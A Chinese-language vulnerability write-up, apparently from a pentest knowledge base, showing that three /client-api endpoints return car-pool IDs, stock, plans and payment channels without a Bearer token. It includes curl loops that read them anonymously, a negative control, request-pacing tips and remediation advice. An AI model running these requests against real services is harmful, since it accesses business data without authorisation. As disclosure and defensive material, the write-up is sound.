# 会员端 /client-api 三条业务端点漏挂 Bearer：裸读车辆池、套餐与支付渠道

## 0. 一句话

同一 `/client-api/*` 前缀下绝大多数端点都要求 `Authorization: Bearer <JWT>`，但 `GET /client-api/grok/carpage`、`/client-api/grok/subtype/list`、`/client-api/pay/list` 三条**完全不校验会话**，零凭据直接返回业务数据：14 个真实车辆池 carID 及其库存数、4 个套餐、收款支付渠道。同前缀另 28 条端点仍 401「Token为空」，构成很干净的端点级对比。

## 1. 前置条件

- 目标会员端 API 明文可达（本例 `http://<ip>:8400`）。
- 零账号 / 零 Cookie / 零 Bearer。
- 直连（`requests(trust_env=False)` 或 `curl --noproxy '*'`）；串行、间隔 ≥1.7s。
- 同族已知边界：`/client-api/gemini/loginToken` 是「不校验会话 + 身份取自客户端 usertoken 参数」的另一条独立缺陷（见 kb `client-api-gemini-logintoken-unauth-usertoken-param-oracle`），不要与本条混为一谈。

## 2. 主判据（三发）

```bash
B=http://<host>:8400
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

for p in /client-api/grok/carpage /client-api/grok/subtype/list /client-api/pay/list; do
  printf '\n== %s\n' "$p"
  curl -sS --noproxy '*' -o "$(basename $p).json" -w '%{http_code} %{size_download}B\n' \
    "$B$p" -H "User-Agent: $UA"
done
```

命中形态：

| 端点 | 零凭据返回 |
|---|---|
| `/client-api/grok/carpage` | 200，车辆池列表：14 条真实 carID + 每款库存数 |
| `/client-api/grok/subtype/list` | 200，子类型/规格清单 |
| `/client-api/pay/list` | 200，4 个套餐 + 收款支付渠道 |

## 3. 阴性对照（必做，这是判据的另一半）

```bash
# 同前缀 28 条兄弟端点，任取几条
for p in /client-api/user/info /client-api/order/list /client-api/gemini/config; do
  curl -sS --noproxy '*' -o /dev/null -w "$p %{http_code} %{size_download}B\n" "$B$p" -H "User-Agent: $UA"
done
# 期望 401 + 「Token为空」
```

只要出现「同前缀 401 一片、这三条 200」的对比，就可断言是**端点级鉴权漏挂**，而不是整段 API 都免鉴权。

## 4. 判据速查

| 观测 | 结论 |
|---|---|
| 三条端点零凭据 200 且 body 含真实 carID/库存/套餐/渠道 | 漏挂成立 |
| 兄弟端点 401「Token为空」 | 证明确有 Bearer 门，且门只漏了这几条 |
| 带上任意/伪造 Bearer 后响应**逐字节不变** | 证明端点根本没读 Authorization，而非"解析失败放行" |
| 换 IP 仍 200 | 与出口无关 |

## 5. 边界（别夸大）

- 已证：匿名读取车辆池与库存、套餐与支付渠道。
- **未证**：carID 不能换成会话 —— `/auth/login?carid=` 无效（该路已在同靶标实测证否）。所以本条止步于业务数据暴露，不是账号接管链。
- 库存与 carID 本身可能用于后续定向，但不要声称能"取车"。

## 6. 失败时的常见原因

1. **打了主站前端域而不是 API 端口**：本族业务端点在 8xxx 明文端口，主站域会回 SPA/404。
2. **用了 https**：明文端口，TLS 失败会被误判成入口不存在。
3. **把 401 的兄弟端点当成"全都 401"**：必须逐条打，端点级漏挂常只涉及少数路径。
4. **携带伪造 Bearer 后看到 401**：说明该端点确实校验（不是本条目标）；注意区分"没带"与"带了假的"两态。
5. **间隔过密**：≥1.7s，出现空回先降速。

## 7. 处置建议

给三条路由补 `authMiddleware`；把 `/client-api/*` 改为默认鉴权、白名单显式开口；车辆池这类内部库存数据不应由会员端 API 直接下发。